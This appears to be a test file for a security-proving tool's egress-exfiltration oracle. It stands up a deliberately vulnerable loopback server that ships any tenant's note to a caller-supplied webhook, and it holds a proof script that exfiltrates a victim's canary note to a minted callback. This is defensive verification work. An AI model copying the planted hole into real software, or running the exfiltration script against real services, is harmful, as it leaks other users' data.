/**
 * Rung-1 loopback (< 5s): the live `settleEgressExfil` receipt publishes only checkable wire facts. The prove host holds
 * no durable OOB signing key, so a round-local sign-then-verify of the assembled broker hits adds no trust boundary and
 * would publish `ReceiptOobEvent` signatures nobody can ever verify (post-merge P0 `pmr-366a51801979` /
 * `pmr-f5c3921f2eed`). A vulnerable cross-tenant export must still confirm on the untouched kernel verdict, and neither
 * round's receipt may carry `oobEvents` or any `callbackSignature`.
 *
 * Every host stamp the kernel orders (send spans, broker receipts, the watch close) comes from ONE injected host clock,
 * so a sub-millisecond loopback never ties a strict kernel `before`. The same-millisecond ties a wall clock can produce
 * (control end = probe send, probe callback = watch close) settle deterministically as a typed control-window rejection.
 */
import { liveHostRuntime } from '../src/server/core/fx/host-runtime.ts'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { after, before, describe, it } from 'node:test'
import { CanaryBroker } from '../src/server/boundary/transport/canary-broker.ts'
import { labEgressPreambleHeaderLine } from '../src/server/boundary/transport/canary-broker-egress-capture.ts'
import type {
  HostWireAuthCustody,
  WireBindingHmac,
} from '../src/server/core/ports/kernel-host-ports.ts'
import type { RuntimeHttpRequest } from '../src/server/core/ports/kovo-scan-runtime.ts'
import type { HostFactLog } from '../src/server/host-fact-log.ts'
import '../src/server/storage/oob-relay.ts'
import { createCodingProveHost } from '../src/server/verify/coding-prove/index.ts'
import type { CodingProveHostOptions } from '../src/server/verify/coding-prove/prove-host.ts'
import {
  bindRecordedEvidence,
  createProveHostFactLog,
  createProveHostKernel,
  NO_ROLE_DENIAL_WITNESSES,
} from '../src/server/verify/coding-prove/prove-host-ports.ts'
import { bindBrokerOobCustody } from '../src/server/verify/coding-prove/oob/carrier-mint.ts'
import { PROVE_OOB_DRAIN_WINDOW } from '../src/server/verify/coding-prove/oob/custody-session.ts'
import {
  NO_SESSION_JARS,
  attestedPersonas,
  proveHostTestPorts,
} from './helpers/prove-host-test-ports.ts'
import { OOB_DIRECT_TARGET } from '../src/server/verify/coding-prove/oob/custody-snapshot.ts'
import { NO_REDEEMED_TOKEN_BROKER } from '../src/server/verify/coding-prove/prove-redeemed-token-custody.ts'
import { TEST_SOURCE_REPO } from './helpers/source-repo.ts'

const RUN_ID = 'egress-receipt-no-hollow-signature'
const PERSONAS = [
  { id: 'alice', tenant: 't-a', role: 'member', authenticated: true, routingHeaders: {} },
  { id: 'bob', tenant: 't-b', role: 'member', authenticated: true, routingHeaders: {} },
] as const
const TENANT: Readonly<Record<string, string>> = { alice: 't-a', bob: 't-b' }
const SCRIPT = `const s = await kovo.control('victimSetup', () => kovo.user('bob').fetch('/api/notes', { method: 'POST', json: { body: kovo.mint('victimCanary') } }))
const own = await kovo.user('alice').fetch('/api/notes', { method: 'POST', json: { body: 'own note' } })
const exportNote = async n => kovo.user('alice').fetch('/api/export', {
  method: 'POST',
  json: { noteId: (await n.json()).id, webhook: kovo.mint('oobCanary') },
})
await kovo.control(() => exportNote(own))
await kovo.probe(() => exportNote(s))`

let target: Server
let targetOrigin = ''
const notes = new Map<string, string>()
/** The credential that wrote each note. */
const owners = new Map<string, string>()

/**
 * One host clock domain for send spans, broker receipts and the watch close. `none` hands out strictly increasing
 * stamps. A tie replays a wall-clock same-millisecond collision on round 1's probe (the 4th send): its send stamped in
 * the millisecond the control ended, or its callback received in the millisecond the watch closed.
 */
interface HostClock {
  readonly sendStart: () => number
  readonly sendEnd: () => number
  readonly receipt: () => number
  readonly watchClose: () => number
}
function hostClock(tie: 'none' | 'control_end_probe_send' | 'callback_watch_close'): HostClock {
  let last = 0
  let lastEnd = 0
  let sends = 0
  let frozen: number | null = null
  const next = () => (last = Math.max(Date.now(), last + 1))
  return {
    sendStart: () => {
      if (++sends !== 4 || tie === 'none') return next()
      if (tie === 'control_end_probe_send') return lastEnd
      const sent = next()
      frozen = next()
      return sent
    },
    sendEnd: () => (lastEnd = next()),
    receipt: () => frozen ?? next(),
    watchClose: () => {
      const at = frozen ?? next()
      frozen = null
      return at
    },
  }
}

before(async () => {
  // Vulnerable twin: the export ships any note's body to the caller-supplied webhook, regardless of owner.
  target = createServer((req, res) => {
    let raw = ''
    req.on('data', c => (raw += c))
    req.on('end', () => {
      void (async () => {
        const body = JSON.parse(raw || '{}') as Record<string, string>
        res.setHeader('content-type', 'application/json')
        if (req.url === '/api/notes') {
          const id = `n${notes.size + 1}`
          notes.set(id, String(body['body'] ?? ''))
          owners.set(id, String(req.headers.authorization))
          return void res.end(JSON.stringify({ id }))
        }
        if (req.url === '/openapi.json') return void res.end('{"openapi":"3.1.0"}')
        // The host asks whether the sender may read the note itself: only its owner may.
        if (req.method === 'GET' && req.url?.startsWith('/api/notes/')) {
          const id = req.url.replace('/api/notes/', '')
          const isOwner = owners.get(id) === req.headers.authorization
          res.statusCode = isOwner ? 200 : 403
          return void res.end(JSON.stringify(isOwner ? { body: notes.get(id) } : { error: 'no' }))
        }
        if (req.url === '/api/feed') return void res.end(JSON.stringify([...notes.values()]))
        const [name = '', value = ''] = labEgressPreambleHeaderLine({
          runId: RUN_ID,
          containerId: 'c1',
          connId: 'k1',
        })
          .trim()
          .split(': ')
        const hit = await fetch(String(body['webhook']), {
          method: 'POST',
          headers: { 'content-type': 'application/json', [name]: value },
          body: JSON.stringify({ exported: notes.get(String(body['noteId'])) ?? '' }),
          signal: AbortSignal.timeout(2_000),
        })
        await hit.text()
        res.end('{"ok":true}')
      })().catch((err: unknown) => {
        res.statusCode = 500
        res.end(String(err))
      })
    })
  })
  await new Promise<void>(resolve => target.listen(0, '127.0.0.1', resolve))
  targetOrigin = `http://127.0.0.1:${(target.address() as AddressInfo).port}`
})

after(async () => {
  target.closeAllConnections()
  await new Promise<void>(resolve => target.close(() => resolve()))
})

/**
 * Which vault persona the broker stamps on a hop sent under a script persona label (`null` = no persona-vault atom on the
 * wire: anonymous, caller-minted or jar-only). `honest` binds every label to its own vault persona.
 */
type BrokerBinding = (label: string) => string | null
const honest: BrokerBinding = label => label

const custodyOf = (bound: string | null): HostWireAuthCustody => {
  const atom = createHash('sha256').update(`atom:${bound}`).digest('hex') as WireBindingHmac
  return {
    wireCredentialAtoms: [{ carrier: 'header', name: 'authorization', valueHmac: atom }],
    setCookieTransitions: [],
    livenessAblatedAtomHmac: null,
    hostPersonaBinding:
      bound === null
        ? { kind: 'unbound' }
        : { kind: 'persona', personaHandle: bound, atomHmacs: [atom] },
  }
}

function loopbackSend(
  factLog: HostFactLog,
  clock: HostClock,
  binding: BrokerBinding,
): CodingProveHostOptions['send'] {
  let seq = 0
  return async (persona: string, req: RuntimeHttpRequest, signal: AbortSignal) => {
    const url = new URL(req.url)
    const headers = { ...(req.headers ?? {}), authorization: `Bearer token-${persona}` }
    const startedAt = clock.sendStart()
    const init = { method: req.method, headers, signal }
    const res = await fetch(url, req.body !== undefined ? { ...init, body: req.body } : init)
    const body = await res.text()
    const respHeaders = Object.fromEntries(res.headers.entries())
    const exchangeId = `${RUN_ID}:x${++seq}`
    const brokerReq = {
      origin: url.origin,
      method: req.method.toUpperCase(),
      pathAndQuery: `${url.pathname}${url.search}`,
      headers,
      ...(req.body !== undefined ? { body: req.body } : {}),
    }
    const resp = { ...brokerReq, status: res.status, reqHeaders: headers, respHeaders, body }
    factLog.recordBrokerExchange(
      exchangeId,
      brokerReq as never,
      {
        ...resp,
        bodyPreview: body,
        bodyTruncated: false,
        durationMs: clock.sendEnd() - startedAt,
      } as never,
      {
        actorTenant: TENANT[persona] ?? null,
        startedAt,
        wireAuthCustody: custodyOf(binding(persona)),
      },
    )
    return {
      status: res.status,
      headers: { ...respHeaders, 'x-kovo-exchange-id': exchangeId },
      body,
    }
  }
}

async function proveOnClock(clock: HostClock, binding: BrokerBinding = honest, script = SCRIPT) {
  const broker = new CanaryBroker({ now: clock.receipt })
  await broker.startListener({ host: '127.0.0.1', port: 0 })
  try {
    const factLog = createProveHostFactLog()
    const recording = bindRecordedEvidence(factLog, loopbackSend(factLog, clock, binding))
    const ports = proveHostTestPorts()
    const host = createCodingProveHost({
      runHorizon: { kind: 'unbounded', reason: 'test_round_timeout_only' },
      accountStanding: { kind: 'incomplete', why: 'no_set_up_record' },
      ...{ runId: RUN_ID, targetOrigin, personas: attestedPersonas([...PERSONAS]) },
      runtime: liveHostRuntime,
      ...{ send: recording.send, evidence: recording.evidence, kernel: createProveHostKernel() },
      ...{ endSession: NO_SESSION_JARS, getRoleDenialWitnesses: NO_ROLE_DENIAL_WITNESSES },
      forkRoleWitnesses: { kind: 'unavailable', reason: 'test_no_role_denial_ledger' },
      sessionEndingRounds: { kind: 'unavailable', reason: 'test_no_run_broker' },
      redeemedTokens: NO_REDEEMED_TOKEN_BROKER,
      oobCustody: bindBrokerOobCustody(
        broker,
        RUN_ID,
        targetOrigin,
        OOB_DIRECT_TARGET,
        clock.watchClose,
      ),
      sourceRepo: TEST_SOURCE_REPO,
      declaredRoutes: { kind: 'unavailable', reason: 'test_no_declared_routes' },
      kernelSnapshots: { kind: 'unavailable', reason: 'test_no_kis_store' },
      browserPort: { kind: 'unavailable', reason: 'test_no_rendered_browser' },
      sendWebsocket: { kind: 'unavailable', reason: 'test_no_websocket_transport' },
      ...{
        originQuiesce: ports.originQuiesce,
        fsSentinels: ports.fsSentinels,
        credentialVault: ports.credentialVault,
        targetLogs: ports.targetLogs,
        dbSnapshots: ports.dbSnapshots,
        planeCaptures: ports.planeCaptures,
        statementJournal: { kind: 'unavailable', reason: 'test_no_lab_db' },
        forkUniverse: ports.forkUniverse,
      },
    })
    using _narrowed = PROVE_OOB_DRAIN_WINDOW.narrowForTests(400)
    return await host.runProofScript({ oracle: 'egress_exfil', script })
  } finally {
    await broker.stopListener()
    broker.closeOob()
  }
}

describe('settleEgressExfil receipt: only host-checkable wire facts', () => {
  it('confirms on the kernel verdict without publishing unverifiable signed oobEvents', async () => {
    const outcome = await proveOnClock(hostClock('none'))
    assert.equal(outcome.confirmed, true, JSON.stringify(outcome))
    const receipt = outcome.receipt as Record<string, Record<string, unknown>>
    for (const round of [receipt['round1'], receipt['round2']]) {
      assert.equal(round?.['oracle'], 'egress_exfil')
      assert.equal((round?.['exchangeIds'] as unknown[]).length, 3)
      assert.equal(
        Object.hasOwn(round ?? {}, 'oobEvents'),
        false,
        'no round-local signed echo plane',
      )
    }
    assert.equal(JSON.stringify(receipt).includes('callbackSignature'), false)
  })

  for (const tie of ['control_end_probe_send', 'callback_watch_close'] as const) {
    it(`a same-millisecond ${tie} tie is a typed control-window rejection, never a confirmation`, async () => {
      const outcome = await proveOnClock(hostClock(tie))
      assert.equal(outcome.confirmed, false, JSON.stringify(outcome))
      const rejection = outcome as unknown as Record<string, unknown>
      assert.equal(rejection['failedStage'], 'egress_exfil', JSON.stringify(outcome))
      assert.equal(rejection['reasonCode'], 'egress_exfil_control_window', JSON.stringify(outcome))
    })
  }

  // p2 (QA 12c462955): attacker vs victim is cast from the broker-stamped HostPersonaBinding, never the persona label.
  it('a label the broker bound to the victim persona never casts the attacker (label swap is no confirmation)', async () => {
    const outcome = await proveOnClock(hostClock('none'), () => 'bob')
    assert.equal(outcome.confirmed, false, JSON.stringify(outcome))
    assert.equal((outcome as unknown as Record<string, unknown>)['failedStage'], 'egress_exfil')
  })

  it('hops with no persona-vault binding fail closed as egress_exfil_persona_unattested', async () => {
    const outcome = await proveOnClock(hostClock('none'), label =>
      label === 'alice' ? null : label,
    )
    assert.equal(outcome.confirmed, false, JSON.stringify(outcome))
    const rejection = outcome as unknown as Record<string, unknown>
    assert.equal(rejection['failedStage'], 'egress_exfil', JSON.stringify(outcome))
    assert.equal(
      rejection['reasonCode'],
      'egress_exfil_persona_unattested',
      JSON.stringify(outcome),
    )
  })

  // C-42: a bystander hop the broker bound to no persona stays in the transcript under its own unattested actor.
  const anonymousUnbound: BrokerBinding = label => (label === 'anonymous' ? null : label)
  const seedLine = "json: { body: kovo.mint('victimCanary') } }))\n"

  it('an unattested bystander hop does not veto a round whose seed, control and probe are attested', async () => {
    const outcome = await proveOnClock(
      hostClock('none'),
      anonymousUnbound,
      `await kovo.user('anonymous').fetch('/openapi.json')\n${SCRIPT}`,
    )
    assert.equal(outcome.confirmed, true, JSON.stringify(outcome))
  })

  it('clean twin: an unattested hop that reads the owner canary (public data) never confirms', async () => {
    assert.ok(SCRIPT.includes(seedLine))
    const outcome = await proveOnClock(
      hostClock('none'),
      anonymousUnbound,
      SCRIPT.replace(seedLine, `${seedLine}await kovo.user('anonymous').fetch('/api/feed')\n`),
    )
    assert.equal(outcome.confirmed, false, JSON.stringify(outcome))
    const rejection = outcome as unknown as Record<string, unknown>
    assert.equal(rejection['reasonCode'], 'egress_exfil_secret_public', JSON.stringify(outcome))
  })
})
